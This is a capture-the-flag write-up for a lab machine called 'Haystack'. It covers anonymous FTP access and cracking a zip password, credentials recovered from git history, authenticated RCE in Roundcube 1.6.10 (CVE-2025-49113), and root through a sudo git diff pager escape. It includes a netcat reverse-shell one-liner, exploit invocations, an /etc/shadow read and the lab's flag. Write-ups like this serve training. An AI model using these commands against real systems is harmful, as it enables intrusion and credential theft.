# Lab Report - Haystack


# Overview 
---
- **Difficulty**: Medium
- **Platform**: Linux
- **Link**: https://www.hacksmarter.org/courses/1574ceb8-4d9a-4177-8b4d-7a398e369552
- Resources:
	- [Roundcube 1.6.10 Authenticated RCE - PoC](https://github.com/hakaioffsec/CVE-2025-49113-exploit).

## Resolution Summary 
---
An exposed FTP server with anonymous login enabled allowed us to retrieve a password protected archive (`app.zip`), which stored a git repository. Upon inspecting git logs, we could recover credentials for the `justin` user. After fuzzing the web application on port 80 for web directories, we found a Roundcube install, to which we could authenticated using our credentials. It was running version 1.6.10, which was vulnerable to Authenticated RCE (CVE-2025-49113), allowing us to gain a foothold on the target. After using our credentials yet again to become `justin` inside our shell, we could access FTP logs, where we discovered the credentials for `gilbert`. After using them to authenticate over SSH, we abused `sudo` over `git diff` pager (`less`) to gain a root shell.  

# Information Gathering 
---
- To begin with, we performed an Nmap scan in order to reveal available services and their versions. We noticed that a web server on port 80 was available, as well as an FTP server with anonymous login allowed: 
```bash
sudo nmap 10.0.30.84 -p- -sCV
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- After accessing the FTP server as `anonymous`, we downloaded the `app.zip` archive to our machine: 
```bash
ftp 10.0.30.84 21
ls
get app.zip
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- The archive was password protected. Therefore, we extracted the hash and cracked it to recover the cleartext password:
```bash
zip2john app.zip > zip_hash.txt
john --wordlist=~/Downloads/rockyou.txt zip_hash.txt
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- Following that, we extracted all the files inside the archive and noticed a `.git` directory: 
```bash
7z x app.zip -ptaekwondo
ls -la
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Upon inspecting the git logs, we noticed two commits, one of which exposed cleartext credentials: 
```bash
git log 
git show f89b4ad40ff87ae42da5bd1c5934ddd23ae54b75
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Next, we focused on the web application. Since the main page did not reveal any particular information, we fuzzed for web directories and discovered a `Roundcube` install: 
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt:FUZZ -u http://10.0.30.84/FUZZ -t 180 -ic
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Upon accessing the `Roundcube` login portal, we used our previously recovered credentials and gained an authenticated access. We discovered that the running version was `1.6.10`: 
```bash
http://10.0.30.84/roundcube/
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


# Exploitation 
---
- Roundcube version 1.6.10 is vulnerable to Authenticated RCE (CVE-2025-49113). We used [this PoC](https://github.com/hakaioffsec/CVE-2025-49113-exploit) to exploit the vulnerability.
- Since we couldn't directly get the output of our executed commands, we decided to inject a time sleep to confirm RCE, which we successfully proved: 
```bash
time php CVE-2025-49113.php http://10.0.30.84/roundcube/ justin 'ArepasConQueso2026!' 'sleep 5'
time php CVE-2025-49113.php http://10.0.30.84/roundcube/ justin 'ArepasConQueso2026!' 'id'
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- Having confirmed RCE, we set up a listener on our machine: 
```bash
penelope -p 80
```

- Then we executed a reverse shell and gained a session on the target: 
```bash
php CVE-2025-49113.php http://10.0.30.84/roundcube/ justin 'ArepasConQueso2026!' 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.200.121.104 80 >/tmp/f'
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


# Privilege Escalation 
---
- First off, we noticed that `justin` was a user on the target. We could log in as him using the credentials we found earlier  `justin:ArepasConQueso2026!`:
```bash
su justin
id
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Noticing that we are port of the `adm` group, we inspected logs under `/var/log` and found cleartext credentials for the `gilbert` user: 
```bash
cat vsftpd.log.1
su gilbert
id
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- **Important note**: Running `sudo -l` from our initial shell would not work (stating that no commands can be run as sudo), we had to log in over SSH in order to be able to get the correct output.
<p align="center">
  <img src="./assets/Screenshots/side1.png" />
</p>


- We logged in as `gilbert` over SSH: 
```bash
ssh gilbert@10.0.30.84
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Upon listing commands we could run as sudo, we noticed that we could use `/usr/bin/git diff`: 
```bash
sudo -l
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


- When using the following command, we confirm that we had arbitrary file read. However, we also notice that a pager (`less`) is being used too (output is truncated): 
```bash
sudo /usr/bin/git diff /dev/null /etc/shadow
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- Since we are running the command under root's security context, `less` is also inheriting root's privileges, which we can abuse to gain a root shell:
	- We run the following inside the pager (`less`) 
```bash
!/bin/sh
id
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


- Finally, we retrieved the flag: 
```bash
cat /root/root.txt && id && ip a
```
<p align="center">
  <img src="./assets/Screenshots/16.png" />
</p>


# Trophy 
---
**Root.txt → `0663bbc5297589a47d30b790c8815e99`**

# Lessons Learned
---
- Once you gain credentials, prefer establishing shell sessions over SSH whenever possible.

- While we ran `git diff` with sudo, `less` inherited the same elevated execution context, and was exploited to escalate to root. 
	- Like a second-order attack
